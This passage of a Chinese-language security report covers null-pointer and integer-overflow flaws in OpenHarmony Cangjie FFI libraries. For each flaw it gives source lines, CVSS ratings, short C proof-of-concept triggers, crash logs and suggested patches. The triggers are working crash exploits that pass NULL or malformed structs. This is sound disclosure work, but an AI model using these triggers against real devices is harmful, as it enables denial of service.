int64_t id = create_by_path("tiny.png", &err);        /* -> id=1, err=0 */
CArrString key = { nullptr, 1 };                       /* head=NULL, size=1 */
get_props(id, key, &value);                            /* image_ffi.cpp:705 SEGV */
```

完整驱动见 `cases/image_cj_props_null_head/poc.c`；脚本 `tools/harness/repro/image_cj_props_null_head/run.sh`。

**运行结果（2026-12-16，真库 libcj_image_ffi.z.so）**：

```
trigger: [run] FfiOHOSCreateImageSourceByPath -> id=1 errCode=0
         [run] trigger GetImageProperties head=0 size=1
         (SIGSEGV) trigger_exit=139
         gdb: pc -> libcj_image_ffi.z.so file offset 0x226c1
         llvm-addr2line(lib.unstripped)：FfiImageImageSourceImplGetImageProperties.cfi image_ffi.cpp:705
control: [run] control GetImageProperties head=0x... size=1（"Orientation"）
         [run] GetImageProperties returned 0，control_exit=0
```

**层级为「真库」**：直接驱动随树产出的 `out/x86_64_virt/multimedia/image_framework/libcj_image_ffi.z.so`，客户端仅用树内 clang + musl sysroot 编译（未复制被测实现）。证据：`tools/harness/repro/image_cj_props_null_head/evidence/{trigger,control,gdb_trigger}.log` 与 `symbolize.txt`。

### 4. 影响分析

- **影响模块**：`foundation/multimedia/image_framework` 的 `libcj_image_ffi.z.so`（CJ 图像属性 FFI）。
- **影响功能**：`FfiImageImageSourceImplGetImageProperties` / `GetImagePropertiesV2` / `ModifyImageProperties`；经 `FfiOHOSCreateImageSourceByPath` 等取得 ImageSource id 后调用。
- **影响版本**：v5.1 / v6.0 / v7.0 与 master（08b939bc）均含未判空循环 → affected；v4.1 无 image_ffi.cpp、v5.0 尚未引入属性数组 FFI → not_affected。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.5）。确定的空指针解引用（真库 SIGSEGV），影响限于调用进程。

### 5. 修复建议

在三个入口循环前校验 `head`/`size` 组合（补丁见 `cases/image_cj_props_null_head/patch.diff`，镜像 `patches/image_cj_props_null_head.patch`）：

```cpp
if (key.size > 0 && key.head == nullptr) {
    IMAGE_LOGE("[ImageSource] key head is nullptr");
    return ERR_IMAGE_INIT_ABNORMAL;      // V2 置 errorInfo.code 后返回
}
```

`ModifyImageProperties` 同时校验 `key` 与 `value`。建议在 CJ FFI 公共层统一提供 `CArrString` 校验 helper，覆盖全部数组参数入口。

---

## ability-cj-want-null-element

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/ability/ability_runtime（CJ Ability FFI 库 libcj_ability_ffi.z.so） |
| 源码文件 | frameworks/cj/ffi/cj_want_ffi.cpp |
| 关键行号 | `FFICJWantCreateWithWantInfo` L132-149（L140 cast、L141 `want->SetElement(*element)`）；`FFICJWantCreateWithWantInfoV2` L151-174（L159-160 同形）；结构定义 `cj_want_ffi.h:29-37,63-64` |
| CVE 编号 | （新发现；master 9e413b4d 仍无修复） |
| CWE 分类 | CWE-476（空指针解引用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | CJ FFI 导出函数将 `CJWantParams.elementName` 直接 `reinterpret_cast` 为 `ElementName*` 并解引用 `SetElement(*element)`，未判空；传 `elementName=NULL` 的零初始化参数即触发空指针解引用（真库 SIGSEGV，返回地址符号化到 cj_want_ffi.cpp:142，run_exit=139） |

```cpp
// cj_want_ffi.cpp L132-142（V2 位于 L151-160）
WantHandle FFICJWantCreateWithWantInfo(CJWantParams params)
{
    Want* want = new (std::nothrow) Want();
    ...
    auto element = reinterpret_cast<ElementName*>(params.elementName);
    want->SetElement(*element);          // elementName == nullptr 时解引用空指针
```

### 2. 漏洞详细描述

`FFICJWantCreateWithWantInfo`（与 V2）是 `libcj_ability_ffi.z.so` 导出的 C 接口，接收按值传入的 `CJWantParams`（字段 `ElementNameHandle elementName` 等）。函数分配 `Want` 后把 `params.elementName` 直接 `reinterpret_cast<ElementName*>` 并调用 `want->SetElement(*element)`，全程不检查句柄是否为空。传零初始化 `CJWantParams`（`elementName=NULL`，其余 `uri/action/wantType/parameters` 置为空串、`flags=0`）时，`SetElement` 对空 `ElementName` 做 `std::string` 拷贝，崩溃于 libc++ `basic_string::__grow_by_and_replace`；gdb 栈上返回地址映射回 `libcj_ability_ffi.z.so` 的 `FFICJWantCreateWithWantInfo.cfi`（`cj_want_ffi.cpp:142`），并可见 `libwant.z.so` 的 `ElementName::GetBundleNameRef`。V2 在 L159-160 同形。

**前置条件（如实说明）**：与 CJ 数组 head 未判空族同类，需直接向 FFI 导出传入畸形 `CJWantParams`（正常 CJ 运行时创建的 `ElementNameHandle` 非空）；影响限于调用进程，按 CWE-476、Medium 5.5 计。对照使用 `FFICJElementNameCreateWithContent` 构造有效句柄，函数正常返回 `WantHandle`。

**上游状态**：本地 2026-12-10 快照与 v5.0/v5.1/v6.0/v7.0 均无判空；2026-12-16 复核 gitcode master 9e413b4d 仍无判空（L140-141、L159-160），未见上游修复，修复建议见本报告补丁。

### 3. PoC 源代码

```c
/* 真库 dlopen 驱动（cases/ability_cj_want_null_element/poc.c） */
CJWantParams params = {0};
params.elementName = NULL;                  /* trigger；control 用 FFICJElementNameCreateWithContent 句柄 */
params.uri = ""; params.action = ""; params.wantType = ""; params.parameters = "{}";
create_want(params);                        /* FFICJWantCreateWithWantInfo → SetElement(*nullptr) */
```

完整驱动见 `cases/ability_cj_want_null_element/poc.c`；脚本 `tools/harness/repro/ability_cj_want_null_element/run.sh`。

**运行结果（2026-12-16，真库 libcj_ability_ffi.z.so）**：

```
trigger: [run] trigger FFICJWantCreateWithWantInfo elementName=0
         (SIGSEGV) trigger_exit=139
         gdb: #0 libc++ basic_string::__grow_by_and_replace；栈返回地址 libcj_ability_ffi file offset 0x27ac9
         llvm-addr2line(lib.unstripped)：FFICJWantCreateWithWantInfo.cfi cj_want_ffi.cpp:142
         （libwant 0x86c9d = ElementName::GetBundleNameRef, element_name.h:40）
control: [run] control valid ElementName handle=0x...
         [run] FFICJWantCreateWithWantInfo returned 0x...，control_exit=0
```

**层级为「真库」**：直接驱动随树产出的 `out/x86_64_virt/ability/ability_runtime/libcj_ability_ffi.z.so`，客户端仅用树内 clang + musl sysroot 编译。证据：`tools/harness/repro/ability_cj_want_null_element/evidence/{trigger,control,gdb_trigger}.log` 与 `symbolize.txt`。

### 4. 影响分析

- **影响模块**：`foundation/ability/ability_runtime` 的 `libcj_ability_ffi.z.so`（CJ Want FFI）。
- **影响功能**：`FFICJWantCreateWithWantInfo` / `FFICJWantCreateWithWantInfoV2`；CJ 侧构造 Want 时调用。
- **影响版本**：v5.0 / v5.1 / v6.0（仅 V1，L31/L39-40）与 v7.0 / master（V1+V2，L140-141/L159-160）均无判空 → affected；v4.1 无 cj_want_ffi.cpp → not_affected。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.5）。确定的空指针解引用（真库 SIGSEGV），影响限于调用进程。

### 5. 修复建议

在两个函数分配 `Want` 前判空（补丁见 `cases/ability_cj_want_null_element/patch.diff`，镜像 `patches/ability_cj_want_null_element.patch`）：

```cpp
if (params.elementName == nullptr) {
    TAG_LOGE(AAFwkTag::DEFAULT, "null elementName");
    return nullptr;
}
```

---

## udmf-record-details-null-head

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/distributeddatamgr/udmf（CJ FFI 库 libcj_unified_data_channel_ffi.z.so） |
| 源码文件 | interfaces/cj/src/unified_record_ffi.cpp |
| 关键行号 | `FfiUDMFFileSetDetails` L109-128（L111 size 相等检查、L121-125 `head[i]` 循环）；`FfiUDMFTextSetDetails` L183-202（L195-199 同形）；结构 `unified_record_impl.h:25-28`（CRecord） |
| CVE 编号 | （新发现；master 770f3433 仍无修复） |
| CWE 分类 | CWE-476（空指针解引用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | File/Text SetDetails 仅校验 keys.size==values.size，未检查 CArrString.head；合法 record id 下传 keys/values 均 {head=NULL,size=1} 即 `std::string{record.keys.head[i]}` 空指针解引用（真库 SIGSEGV，unified_record_ffi.cpp:122，run_exit=139），影响限调用进程 |

```cpp
int64_t FfiUDMFFileSetDetails(int64_t id, CRecord record)
{
    if (record.keys.size != record.values.size) { ... }          // L111 仅比较 size
    auto instance = FFIData::GetData<CUnifiedRecord>(id);
    ...
    for (int64_t i = 0; i < record.keys.size; i++) {
        std::string key{record.keys.head[i]};                    // L122 head 未判空
        std::string value{record.values.head[i]};
        details[key] = value;
    }
```

### 2. 漏洞详细描述

`FfiUDMFFileSetDetails` 与 `FfiUDMFTextSetDetails` 接收按值传入的 `CRecord`（两个 `CArrString{char** head; int64_t size;}`）。两函数只比较 `keys.size` 与 `values.size`，在取得合法 `CUnifiedRecord` 后直接以 `size` 为边界访问 `keys.head[i]` 与 `values.head[i]`，对 `head == nullptr` 无任何校验；`head` 为空的非空数组在第一次迭代即解引用空指针。`FfiUDMFFileSetDetails` 的 L122 先执行 `std::string key{record.keys.head[i]}`，真库实测在此触发 SIGSEGV。

**前置条件（如实说明）**：`CRecord` 由 CJ 调用方填充，正常编译器生成的数组 head 非空；本条属于 CJ FFI 数组结构体 `{head,size}` 信任边界缺陷（与本案族 UDMF/IPC/KV 等 head 未判空同类），需直接以畸形 `CRecord` 调用导出。影响限于调用进程，按 CWE-476、Medium 5.5 计。

**上游状态**：v6.0/v7.0/master 同形；2026-12-16 复核 master 770f3433 仍无 head 判空，未见上游修复。

### 3. PoC 源代码

```c
/* 真库 dlopen 驱动（cases/udmf_record_details_null_head/poc.c） */
int64_t id = ctor_with_type("general.file");          /* FfiUDMFUnifiedRecordConstructorwithOnlyType -> 1 */
CRecord record = { { nullptr, 1 }, { nullptr, 1 } };  /* keys/values head=NULL, size=1 */
FfiUDMFFileSetDetails(id, record);                    /* unified_record_ffi.cpp:122 SEGV */
```

完整驱动见 `cases/udmf_record_details_null_head/poc.c`；脚本 `tools/harness/repro/udmf_record_details_null_head/run.sh`。

**运行结果（2026-12-16，真库 libcj_unified_data_channel_ffi.z.so）**：

```
trigger: [run] FfiUDMFUnifiedRecordConstructorwithOnlyType("general.file") -> id=1
         [run] trigger FileSetDetails keys.head=0 keys.size=1 values.head=0 values.size=1
         (SIGSEGV) trigger_exit=139
         gdb: pc -> libcj_unified_data_channel_ffi.z.so file offset 0x1c681
         llvm-addr2line(lib.unstripped)：FfiUDMFFileSetDetails.cfi unified_record_ffi.cpp:122
control: [run] control FileSetDetails keys.head=0x... keys.size=1 values.head=0x... values.size=1
         [run] FfiUDMFFileSetDetails returned 0，control_exit=0
```

**层级为「真库」**：直接驱动随树产出的 `out/x86_64_virt/distributeddatamgr/udmf/libcj_unified_data_channel_ffi.z.so`，客户端仅用树内 clang + musl sysroot 编译。证据：`tools/harness/repro/udmf_record_details_null_head/evidence/{trigger,control,gdb_trigger}.log` 与 `symbolize.txt`。

### 4. 影响分析

- **影响模块**：`foundation/distributeddatamgr/udmf` 的 `libcj_unified_data_channel_ffi.z.so`。
- **影响功能**：`FfiUDMFFileSetDetails` / `FfiUDMFTextSetDetails`（CJ UDMF 文件/文本记录详情设置）。
- **影响版本**：v6.0 / v7.0 / master（770f3433）含该两函数且无 head 判空 → affected；v4.1 / v5.0 无 unified_record_ffi.cpp、v5.1 尚未引入 CRecord 详情 FFI → not_affected。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.5）。确定的空指针解引用（真库 SIGSEGV），影响限于调用进程。

### 5. 修复建议

在 size 一致性校验后增加 head 判空，并在循环内对 key/value 元素判空（补丁 `cases/udmf_record_details_null_head/patch.diff`，镜像 `patches/udmf_record_details_null_head.patch`）：

```cpp
if ((record.keys.size > 0 && record.keys.head == nullptr) ||
    (record.values.size > 0 && record.values.head == nullptr)) {
    return ERR_INIT_FAILED;
}
```

---

## udmf-record-null-type

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/distributeddatamgr/udmf（CJ FFI 库 libcj_unified_data_channel_ffi.z.so） |
| 源码文件 | interfaces/cj/src/unified_record_ffi.cpp；interfaces/cj/src/unified_record_impl.cpp |
| 关键行号 | `FfiUDMFUnifiedRecordConstructorwithOnlyType` L41-48；`FfiUDMFUnifiedRecordGetType` L59-66；`CUnifiedRecord::CUnifiedRecord(const char*)` impl L161-166（!type 仅 LOGE return）；`CUnifiedRecord::GetType` impl L243-247（L245 解引用 unifiedRecord_） |
| CVE 编号 | （新发现；master 770f3433 仍无修复） |
| CWE 分类 | CWE-476（空指针解引用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | null type 构造仅记录日志后返回，unifiedRecord_ 保持空 shared_ptr，但 FFI 仍返回合法 id；随后 GetType 执行 `unifiedRecord_->GetType()` 空指针解引用（真库 SIGSEGV，unified_record_impl.cpp:245，run_exit=139），影响限调用进程 |

```cpp
// unified_record_ffi.cpp L41-47
int64_t FfiUDMFUnifiedRecordConstructorwithOnlyType(const char *type)
{
    auto nativeCJUnifiedRecord = FFIData::Create<CUnifiedRecord>(type);
    ...
    return nativeCJUnifiedRecord->GetID();
}
// unified_record_impl.cpp L161-166, L243-246
CUnifiedRecord::CUnifiedRecord(const char *type)
{
    if (!type) { LOGE("...type is null."); return; }   // unifiedRecord_ 保持空
    ...
}
char *CUnifiedRecord::GetType()
{
    std::string ret = UtdUtils::GetUtdIdFromUtdEnum(this->unifiedRecord_->GetType()); // L245
```

### 2. 漏洞详细描述

`FfiUDMFUnifiedRecordConstructorwithOnlyType(nullptr)` 经 `FFIData::Create<CUnifiedRecord>(nullptr)` 构造对象；`CUnifiedRecord(const char*)` 检测到 `!type` 后只打日志并提前返回，成员 `unifiedRecord_` 仍是默认构造的空 `std::shared_ptr`，但 `FFIData::Create` 仍视为成功并返回该对象 id（实测 id=1）。随后任何读取该记录状态的调用（`FfiUDMFUnifiedRecordGetType` → `CUnifiedRecord::GetType`，或 `GetValue`）直接解引用 `unifiedRecord_`，在 `unified_record_impl.cpp:245` 触发 SIGSEGV。`FfiUDMFUnifiedRecordConstructorwithType(type, value)` 同类缺少 null 检查。

**前置条件（如实说明）**：需直接向 FFI 导出传 `type=NULL`（正常 CJ 运行时传入合法 UTD 类型字符串）；构造成功后返回的是合法 id，后续 GetType 的行为是库自身状态不一致导致。影响限于调用进程，按 CWE-476、Medium 5.5 计。

**上游状态**：v5.1 仅含 withType 两参入口（同缺 null 校验，空 type 在 `IsValidUtdId(type)` 的 std::string 隐式构造处崩溃）；v6.0/v7.0/master 含 withOnlyType 且 GetType 无判空。2026-12-16 复核 master 770f3433 仍无修复。

### 3. PoC 源代码

```c
/* 真库 dlopen 驱动（cases/udmf_record_null_type/poc.c） */
int64_t id = ctor_with_type(NULL);   /* FfiUDMFUnifiedRecordConstructorwithOnlyType -> id=1 */
char *type = FfiUDMFUnifiedRecordGetType(id);  /* unifiedRecord_->GetType() 空指针解引用 */
```

完整驱动见 `cases/udmf_record_null_type/poc.c`；脚本 `tools/harness/repro/udmf_record_null_type/run.sh`。

**运行结果（2026-12-16，真库 libcj_unified_data_channel_ffi.z.so）**：

```
trigger: [run] trigger ConstructorwithOnlyType(NULL) -> id=1
         (SIGSEGV) trigger_exit=139
         gdb: pc -> libcj_unified_data_channel_ffi.z.so file offset 0x1b2af
         llvm-addr2line(lib.unstripped)：CUnifiedRecord::GetType() unified_record_impl.cpp:245
         栈返回地址 0x24b60 = FfiUDMFUnifiedRecordGetType
control: [run] control ConstructorwithOnlyType("general.file") -> id=1
         [run] FfiUDMFUnifiedRecordGetType returned "general.file"，control_exit=0
```

**层级为「真库」**：直接驱动随树产出的 `out/x86_64_virt/distributeddatamgr/udmf/libcj_unified_data_channel_ffi.z.so`。证据：`tools/harness/repro/udmf_record_null_type/evidence/{trigger,control,gdb_trigger}.log` 与 `symbolize.txt`。

### 4. 影响分析

- **影响模块**：`foundation/distributeddatamgr/udmf` 的 `libcj_unified_data_channel_ffi.z.so`。
- **影响功能**：`FfiUDMFUnifiedRecordConstructorwithOnlyType` / `withType` → `FfiUDMFUnifiedRecordGetType` / `GetValue`。
- **影响版本**：v6.0 / v7.0 / master（770f3433）含 withOnlyType 且 GetType 无判空 → affected；v5.1 两参 withType 同缺 null type 校验 → affected（同因，入口不同）；v4.1 / v5.0 无 unified_record_ffi.cpp → not_affected。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.5）。确定的空指针解引用（真库 SIGSEGV），影响限于调用进程。

### 5. 修复建议

FFI 构造入口对 null type 返回 -1，GetType/GetValue 对 `unifiedRecord_` 判空（补丁 `cases/udmf_record_null_type/patch.diff`，镜像 `patches/udmf_record_null_type.patch`）：

```cpp
if (type == nullptr) { LOGE("CUnifiedRecord failed, type is null."); return -1; }
...
if (this->unifiedRecord_ == nullptr) { return nullptr; }   // GetType（GetValue 返回 CJValueType{}）
```

---

## color-cj-null-errptr

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/graphic/graphic_2d（CJ 颜色管理 FFI 库 libcj_color_manager_ffi.z.so） |
| 源码文件 | interfaces/kits/cj/color_manager/color_mgr_ffi.cpp；interfaces/kits/cj/color_manager/cj_color_manager.cpp |
| 关键行号 | `CJ_ColorMgrCreate` L45-58（v7/master L50-53）；`CJ_ColorMgrGetColorSpaceName` L64-74；`CJ_ColorMgrGetWhitePoint` L76-99；`CJ_ColorMgrGetGamma` L101-111（错误分支 `*errCode = ...` L69/L81/L106）；`CjColorManager::create(..., int32_t&)` cj_color_manager.cpp:46-52 |
| CVE 编号 | （新发现；master edaa315d 仍无修复） |
| CWE 分类 | CWE-476（空指针解引用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | FFI 导出入口未校验 errCode 输出指针为空即传入并按引用/解引用使用；传 errCode=NULL 在 CjColorManager::create（cj_color_manager.cpp:49）/CJ_ColorMgrCreate.cfi（color_mgr_ffi.cpp:53）触发空地址读写 SIGSEGV（run_exit=139），影响限调用进程 |

```cpp
// color_mgr_ffi.cpp（本地修复前形态）
int64_t CJ_ColorMgrCreate(ColorSpacePrimaries primaries, float gamma, int32_t* errCode)
{
    std::shared_ptr<ColorSpace> ptr = CjColorManager::create(primaries, gamma, *errCode); // L50 解引用
    if (*errCode != OK || ptr == nullptr) {                                             // L52
        return 0;
    }
...
float CJ_ColorMgrGetGamma(int64_t id, int32_t* errCode)
{
    auto native = FFIData::GetData<CjColorManager>(id);
    if (native == nullptr) {
        *errCode = static_cast<int32_t>(CJ_TO_ERROR_CODE_MAP.at(CMError::CM_ERROR_INVALID_ENUM_USAGE)); // L106
        return 0;
    }
```

### 2. 漏洞详细描述

`CJ_ColorMgrCreate` 把调用方传入的 `errCode` 指针直接交给 `CjColorManager::create(primaries, gamma, *errCode)` 并在返回后继续解引用 `*errCode`，全过程没有 `errCode == nullptr` 判断；传 `errCode=NULL` 时在 `cj_color_manager.cpp:49` 发生空地址访问（v5.0-v6.0 则在其后 `if (*errCode != OK...)` 处崩溃，同一缺失校验）。同文件三个 getter 在 `native == nullptr` 错误分支亦直接写 `*errCode`；2026-12-16 额外实测 `CJ_ColorMgrGetGamma(0, nullptr)` 在 `color_mgr_ffi.cpp:106` SIGSEGV。`ColorSpacePrimaries` 为 8 个 float 的平面色度坐标，`CJ_ColorMgrCreate` 接受合法 primaries 与 gamma 后即进入上述路径。

**前置条件（如实说明）**：正常 CJ 运行时传入栈上 errCode 变量地址；本条为 FFI 导出边界对输出指针缺少判空的 CWE-476（与 udmf/ipc 等 FFI 空指针族同类），需直接调用导出符号并传 `errCode=NULL`。影响限于调用进程，按 Medium 5.5 计。

**上游状态**：v5.0/v5.1/v6.0 同一文件（3325B）已有 `CJ_ColorMgrCreate` 的无判空解引用；v7.0/master（3908B）进一步在 getter 错误分支直接写 `*errCode`。2026-12-16 复核 master edaa315d 仍无判空修复。

### 3. PoC 源代码

```c
/* 真库 dlopen 驱动（cases/color_cj_null_errptr/poc.c） */
ColorSpacePrimaries p = { 0.64f, 0.33f, 0.30f, 0.60f, 0.15f, 0.06f, 0.3127f, 0.3290f };
CJ_ColorMgrCreate(p, 2.2f, NULL);   /* cj_color_manager.cpp:49 / color_mgr_ffi.cpp:53 SEGV */
```

完整驱动见 `cases/color_cj_null_errptr/poc.c`；脚本 `tools/harness/repro/color_cj_null_errptr/run.sh`。

**运行结果（2026-12-16，真库 libcj_color_manager_ffi.z.so）**：

```
trigger: [run] trigger CJ_ColorMgrCreate(errCode=0)
         (SIGSEGV) trigger_exit=139
         gdb: pc -> libcj_color_manager_ffi.z.so file offset 0x5085
         llvm-addr2line(lib.unstripped)：CjColorManager::create(...) cj_color_manager.cpp:49
         调用帧 CJ_ColorMgrCreate.cfi color_mgr_ffi.cpp:53
control: [run] control CJ_ColorMgrCreate(errCode=0x...)
         [run] returned id=1 err=0，control_exit=0
```

**层级为「真库」**：直接驱动随树产出的 `out/x86_64_virt/graphic/graphic_2d/libcj_color_manager_ffi.z.so`，客户端仅用树内 clang + musl sysroot 编译。证据：`tools/harness/repro/color_cj_null_errptr/evidence/{trigger,control,gdb_trigger}.log` 与 `symbolize.txt`。

### 4. 影响分析

- **影响模块**：`foundation/graphic/graphic_2d` 的 `libcj_color_manager_ffi.z.so`（CJ 色彩管理 FFI）。
- **影响功能**：`CJ_ColorMgrCreate` 及 `CJ_ColorMgrGetColorSpaceName` / `GetWhitePoint` / `GetGamma` 的 errCode 读写路径。
- **影响版本**：v5.0 / v5.1 / v6.0（3325B，Create 路径无判空）、v7.0（4694cb8d）与 master（edaa315d）均受影响 → affected；v4.1 无 color_mgr_ffi.cpp → not_affected。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.5）。确定的空指针读写（真库 SIGSEGV），影响限于调用进程。

### 5. 修复建议

在各入口首行判空 errCode（GetWhitePoint 返回 nullptr，其余返回 0；补丁 `cases/color_cj_null_errptr/patch.diff`，镜像 `patches/color_cj_null_errptr.patch`）：

```cpp
if (errCode == nullptr) {
    CMLOGE("[ColorMgr] CJ_ColorMgrCreate errCode is nullptr");
    return 0;
}
```

同时建议对 `CJ_ColorMgrCreateByColorSpace` 的 `int64_t* id` 做同类判空。

---

---


## bundle-cj-zip-null-errptr

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/bundlemanager/bundle_framework（CJ Bundle FFI 库 libcj_bundle_manager_ffi.z.so） |
| 源码文件 | interfaces/kits/cj/src/zip_ffi.cpp；gzip_ffi.cpp；checksum_ffi.cpp |
| 关键行号 | `FfiBundleManagerZipCompress` zip_ffi.cpp:408-418（L410 `*errCode = 0;`）；zip_ffi.cpp 共 13 处（L410/423/436/448/460/473/485/497/509/521/533/545/581）；gzip_ffi.cpp 8 处（L145/158/171/183/195/207/219/231）；checksum_ffi.cpp 1 处（L49） |
| CVE 编号 | （新发现；master 907747dd 仍无修复） |
| CWE 分类 | CWE-476（空指针解引用） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | 22 个 CJ FFI 导出入口在参数校验前无条件写 `*errCode = 0;`；errCode 为可空输出指针，传 NULL 于 zip_ffi.cpp:410 写空地址 SIGSEGV（真库 run_exit=139），影响限调用进程 |

```cpp
// zip_ffi.cpp（本地修复前形态）
FFI_EXPORT void FfiBundleManagerZipCompress(void* ffiInst, ZipCompressParam* param, int32_t* errCode)
{
    *errCode = 0;                                  // L410 未判 errCode 即解引用
    if (ffiInst == nullptr || param == nullptr) {
        *errCode = ERR_ZLIB_INTERNAL_STRUCT_ERROR;
        APP_LOGE("FfiBundleManagerZipCompress param check failed");
        return;
    }
    ...
}
```

### 2. 漏洞详细描述

`zip_ffi.cpp` / `gzip_ffi.cpp` / `checksum_ffi.cpp` 的 22 个导出入口统一把 `int32_t* errCode` 当作调用方提供的输出指针，但首条语句即是 `*errCode = 0;`，随后才检查 `ffiInst`、`param`、`mode` 等参数。全部入口均未判断 `errCode == nullptr`，因此传入空输出指针即在函数序言写地址 0，属于确定的空指针写。代表性入口 `FfiBundleManagerZipCompress`（L408）在 L410 执行 `*errCode = 0;`；同族包括 Zip* 13 个、GZip* 8 个、ChecksumCrc32 1 个。

**前置条件（如实说明）**：正常 CJ 运行时传入栈上 errCode 变量地址；本条为 FFI 导出边界对输出指针缺少判空的 CWE-476（与 color_cj_null_errptr / udmf 等 FFI 空指针族同类），需直接调用导出符号并传 `errCode=NULL`。`ZipInstCreate` 不依赖服务端，可纯本地复现。影响限于调用进程，按 Medium 5.5 计。

**上游状态**：v6.0/v7.0/master 三个文件中 `*errCode = 0;` 仍位于参数校验之前（22 处），2026-12-16 复核 gitcode master 907747dd 仍无判空修复；v4.1 无 CJ 目录、v5.0 无这三个文件、v5.1 zip_ffi.cpp 为无 errCode 的旧 API，均不受影响。

### 3. PoC 源代码

```c
/* 真库 dlopen 驱动（cases/bundle_cj_zip_null_errptr/poc.c） */
void *inst = FfiBundleManagerZipInstCreate();
ZipCompressParam param = { dest, 128, src, 14, -1, -1, 6 };
FfiBundleManagerZipCompress(inst, &param, NULL);   /* zip_ffi.cpp:410 SEGV */
```

完整驱动见 `cases/bundle_cj_zip_null_errptr/poc.c`；脚本 `tools/harness/repro/bundle_cj_zip_null_errptr/run.sh`。

**运行结果（2026-12-16，真库 libcj_bundle_manager_ffi.z.so）**：

```
trigger: [run] trigger FfiBundleManagerZipCompress(inst=0x..., destBufLen=128, errCode=0)
         (SIGSEGV) trigger_exit=139
         gdb: pc -> libcj_bundle_manager_ffi.z.so file offset 0x4e784
         llvm-addr2line(lib.unstripped)：FfiBundleManagerZipCompress.cfi zip_ffi.cpp:410
control: [run] control FfiBundleManagerZipCompress(inst=0x..., destBufLen=128, errCode=0x...)
         [run] returned err=0 outStatus=0 outDestLen=22，control_exit=0
```

**层级为「真库」**：直接驱动随树产出的 `out/x86_64_virt/bundlemanager/bundle_framework/libcj_bundle_manager_ffi.z.so`，客户端仅用树内 clang + musl sysroot 编译。证据：`tools/harness/repro/bundle_cj_zip_null_errptr/evidence/{trigger,control,gdb_trigger}.log` 与 `symbolize.txt`。

### 4. 影响分析

- **影响模块**：`foundation/bundlemanager/bundle_framework` 的 `libcj_bundle_manager_ffi.z.so`（CJ Bundle/压缩 FFI）。
- **影响功能**：`FfiBundleManagerZip*`（13 个）、`FfiBundleManagerGZip*`（8 个）、`FfiBundleManagerChecksumCrc32`（1 个）的 errCode 入口。
- **影响版本**：v6.0（927d4969）、v7.0（5e3923a4）、master（907747dd）均 affected；v4.1/v5.0/v5.1 not_affected。见 `IMPACT_MATRIX.md`。
- **严重程度**：Medium（5.5）。确定的空指针写（真库 SIGSEGV），影响限于调用进程。

### 5. 修复建议

在 22 个入口首行判空 errCode 并立即返回（void 返回、整型返回 0、`char*` 返回 nullptr；补丁 `cases/bundle_cj_zip_null_errptr/patch.diff`，镜像 `patches/bundle_cj_zip_null_errptr.patch`）：

```cpp
if (errCode == nullptr) {
    APP_LOGE("FfiBundleManagerZipCompress param check failed");
    return;
}
*errCode = 0;
```

---

## ipc-cj-write-array-len-overflow

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/communication/ipc/interfaces/innerkits/cj（CJ IPC FFI 库 libcj_ipc_ffi.z.so） |
| 源码文件 | interfaces/innerkits/cj/src/message_sequence_impl.cpp |
| 关键行号 | `CJ_WriteIntArray` L411-432（容量预检 L416 `BYTE_SIZE_32 * (value.len + 1)`，越界读循环 L419-426）；同族 `CJ_WriteByteArray` L372、`CJ_WriteShortArray` L394、`CJ_WriteBooleanArray` L504、`CJ_WriteCharArray` L526 |
| CVE 编号 | （新发现；master a7ebe7f5 仍无修复） |
| CWE 分类 | CWE-190（整数溢出/回绕）→ CWE-125（越界读） |
| 严重程度 | Medium（CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5） |
| 评级依据 | `(value.len + 1)` 在 uint32_t 回绕，使 `CheckWriteCapacity` 收到 0 放行；随树真库 UBSan minimal 在 `incl` 处 trap（add-overflow，SIGILL run_exit=132，message_sequence_impl.cpp:416）；无插桩构建将循环读取 `data[i]` 越界；影响限调用进程 |

```cpp
// message_sequence_impl.cpp（本地修复前形态）
int32_t MessageSequenceImpl::CJ_WriteIntArray(CJIntArray value)
{
    if (nativeParcel_ == nullptr) {
        return errorDesc::WRITE_DATA_TO_MESSAGE_SEQUENCE_ERROR;
    }
    if (CheckWriteCapacity(BYTE_SIZE_32 * (value.len + 1))) {  // L416: (uint32)(len+1) 回绕
        ...
        for (size_t i = 0; i < value.len; i++) {
            result = nativeParcel_->WriteInt32(value.data[i]);  // L422: 越界读
```

### 2. 漏洞详细描述

`CJIntArray.len` 为 `uint32_t`（`ipc_utils_ffi.h:79-122`）。`CJ_WriteIntArray` 在 L416 用 `BYTE_SIZE_32 * (value.len + 1)` 估计待写容量：括号内加法以 32 位无符号计算，`len=0xFFFFFFFF` 时 `len+1` 回绕为 0，`CheckWriteCapacity(0)` 通过，随后 `for (i = 0; i < value.len; i++)` 从 `value.data[i]` 连续读取最多 2^32 个 int32 写入 Parcel——容量上限检查被绕过并发生越界读。`CJ_WriteByteArray`（L372，`BYTE_SIZE_8 * (value.len + 1)`）、`CJ_WriteShortArray`（L394）、`CJ_WriteBooleanArray`（L504）、`CJ_WriteCharArray`（L526）四处同形（`0x3FFFFFFF` 等值同样使 `BYTE_SIZE_32 * (len+1)` 在 32 位内回绕为 0）。

